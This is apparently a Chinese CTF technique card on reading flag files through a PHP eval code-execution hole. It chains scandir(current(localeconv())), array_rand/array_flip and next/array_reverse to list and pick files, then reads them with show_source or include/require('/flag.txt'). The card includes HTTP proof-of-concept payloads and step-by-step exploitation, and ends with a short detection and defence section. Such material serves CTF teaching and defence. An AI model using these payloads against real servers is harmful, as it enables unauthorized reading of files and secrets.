---
id: web-php-rce-eval-function-chain-flag-selection
title: PHP eval 下用函数链定位与读取 flag：localeconv+scandir 列目录、array_rand/next 选取、include/require 读文件
type: scenario
domain: web
path: web/php/rce
technique: php-eval-function-chain-file-selection
aliases:
- array_rand(array_flip(scandir(current(localeconv()))))
- next(array_reverse(scandir()))
- require /flag.txt
- highlight_file 禁用后 include 读文件
- 随机择取键位
tags:
- php
- rce
- eval
- localeconv
- scandir
- array-rand
- array-reverse
- include
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V841
  verified_at: '2026-11-16T03:17:50+08:00'
  notes: 已对照原文与图20-24核对：var_dump(scandir(current(localeconv()))) 回显 array(4) 含 flag.php/index.php（图20）；show_source(array_rand(array_flip(scandir(current(localeconv()))))) 得到 flag（图21）；var_dump(scandir('../../..')) 顶层列表含 flag.txt（图22）；require/include 读取 /flag.txt（图23）；show_source(next(array_reverse(scandir(current(localeconv()))))) 读出 flag（图24，含 next 按引用传参 Notice 不影响结果）。dedup 除自身外均 related/new，与 chdir 白名单卡非同链。原文未标注版本，未设置 affected_versions。
---

## 一句话结论

在可执行任意 PHP 的 `eval($_POST['c'])` 场景里，即使不知道 flag 文件名或 `highlight_file` 被禁用，也能用纯 PHP 函数链完成「列目录 → 选取文件 → 读取」：用 `current(localeconv())` 取 `.` 当目录传给 `scandir()` 列文件；目标文件名不确定时用 `array_rand(array_flip(scandir(...)))` 随机挑一个多次尝试，或已知位置时用 `next(array_reverse(scandir(...)))` 取逆序第二个；`show_source` 不可用时改用 `include`/`require` 读取 txt 文件内容。

## 原理

- **无需引号/数字的目录名**：`localeconv()` 返回本地化格式数组，第一个元素是小数点字符串 `.`；`current(localeconv())` 即得到 `"."`，可作为 `scandir()` 的参数，避免在 payload 中出现引号和点号限制问题。
- **列目录**：`scandir(".")` 返回当前目录所有条目，前两项固定为 `.` 与 `..`；用 `var_dump`/`print_r` 回显即可看到同目录下的 `flag.php`、`index.php` 等文件。
- **随机选取**：`array_flip(scandir(...))` 把文件列表的「值→键」翻转（文件名变为键），`array_rand(...)` 随机返回一个键名即文件名，`show_source(...)` 输出其内容；文件数量少时多提交几次即可命中 flag 文件。
- **按位置选取**：`array_reverse(scandir(...))` 逆序后 flag 文件可能落在可预期的位置（如倒数第二个变正数第二个），`next()` 把内部指针移到第二个元素并返回，`show_source()` 直接读取，无需随机尝试。
- **读取非 PHP 文件**：`show_source`/`highlight_file` 被 `disable_functions` 禁用时，`include`/`require` 仍可把目标文件内容输出；对 `.txt` 等非 PHP 文件，包含即原样输出内容，而 `.php` 文件会被执行、源码不回显，因此读 txt 型 flag 时优先 `include`/`require`。
- **路径跳转**：目标不在当前目录时先用 `var_dump(scandir("../../.."))` 等探索上层目录，再包含绝对路径文件。

## 触发条件

- 存在 `eval($_POST[...])` / `eval($_GET[...])` 等任意代码执行点，且未禁用 `scandir`、`localeconv`、`array_rand`、`array_flip`、`array_reverse`、`show_source`、`include` 等函数（按实际 disable_functions 调整）。
- 攻击者只需一次执行即可回显函数返回值（eval 后 echo/var_dump 或函数自身输出）。
- `show_source`/`highlight_file` 是否禁用决定读取手法；flag 文件在当前目录或可探索到的路径。

## 利用步骤

1. 提交 `c=var_dump(scandir(current(localeconv())));` 列出当前目录，确认 flag 文件名与位置。
2. 若 flag 文件名不确定且同目录候选少：提交 `c=show_source(array_rand(array_flip(scandir(current(localeconv())))));`，多次请求直到命中 flag 文件。
3. 若已知 flag 位于目录中的固定序位（如倒数第二个）：提交 `c=show_source(next(array_reverse(scandir(current(localeconv())))));` 一次读取。
4. 若 `show_source`/`highlight_file` 被禁用且 flag 为 txt：先 `c=var_dump(scandir("../../.."));` 找到路径，再 `c=require("/flag.txt");` 或 `c=include("/flag.txt");` 输出内容。
5. 注意 `.php` 文件用 include 会执行而非显示源码，需要源码时改用 `php://filter/read=convert.base64-encode/resource=...`。

## PoC

列目录：

```http
POST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

c=var_dump(scandir(current(localeconv())));
```

随机选取同目录文件读取（多次尝试）：

```http
c=show_source(array_rand(array_flip(scandir(current(localeconv())))));
```

按逆序位置读取：

```http
c=show_source(next(array_reverse(scandir(current(localeconv())))));
```

`highlight_file` 被禁用时读 root 下 txt：

```http
c=require("/flag.txt");
```

## 变体与关联

- 基础无参构造（localeconv + scandir + next + chdir 上跳到根目录）见 [[web-php-rce-no-param-localeconv-scandir-chdir]]；本卡聚焦同目录文件的随机/按位选取与禁用高亮函数后的 include 读取。
- 读源码的通用原语见 [[web-php-file-inclusion-php-filter-base64-source-read]]。
- 其他 eval 下取外部数据的手法见 [[web-php-rce-no-param-get-defined-vars]]、[[web-php-rce-eval-var-dump-superglobal-variable-function]]。

## 检测与防御

- **根除**：避免 eval 处理用户输入；确需动态执行时使用受限模板/表达式引擎并加白名单。
- **函数禁用**：`disable_functions` 覆盖 `scandir`、`show_source`、`highlight_file`、`include`/`require` 无法直接禁用时用 open_basedir 限制目录；限制 Web 进程对 flag/敏感目录的读取权限。
- **检测**：eval 参数出现 `scandir`、`localeconv`、`array_rand`、`array_flip`、`array_reverse`、`show_source`、`include`/`require` 等组合时告警；同一来源短时间反复请求且响应内容变化（随机选取尝试）也可作为特征。
